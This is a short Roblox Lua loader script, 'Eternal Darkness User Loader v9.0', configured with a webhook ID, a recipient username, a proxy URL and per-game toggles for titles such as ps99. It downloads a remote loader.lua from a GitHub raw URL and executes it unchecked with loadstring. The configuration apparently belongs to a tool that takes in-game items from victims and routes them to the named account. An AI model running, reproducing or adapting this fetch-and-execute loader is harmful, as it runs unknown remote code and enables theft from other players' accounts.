-- Eternal Darkness User Loader v9.0
-- Generated for: "Discord User"
-- File ID: "e7b86818aa55568b43a5deb58e6a2a1e"

_G.ED_CONFIG = {
    WEBHOOK_ID = "7b419ebd07be5d8523e712b96ef2ffe4",
    USERNAMES = {"Zizoouu11"},
    PROXY_URL = "https://eternal-darkness.eu/apis/proxy/",
    USERNAME = "Discord User",
    ENABLED_GAMES = {["mm2"]=false,["ps99"]=true,["adm"]=false,["sab"]=false,["gag2"]=false,["sp"]=false,["bb"]=false,},
    CUSTOM_SCRIPTS = {}
}

local MainLoaderUrl = "https://raw.githubusercontent.com/outhackernuls090-hash/eternal/refs/heads/main/loader.lua"
local Success, Result = pcall(function()
    return game:HttpGet(MainLoaderUrl, true)
end)
if not Success or not Result or #Result == 0 then
    warn("[ED] Failed to load Main Loader")
    return
end
local _fn = (loadstring or load)(Result)
if type(_fn) == 'function' then
    local ok, _err = pcall(_fn)
    if not ok then warn('[ED] Error executing main loader: '..tostring(_err)) end
else
    warn('[ED] loadstring/load not available, cannot execute loaded code')
end
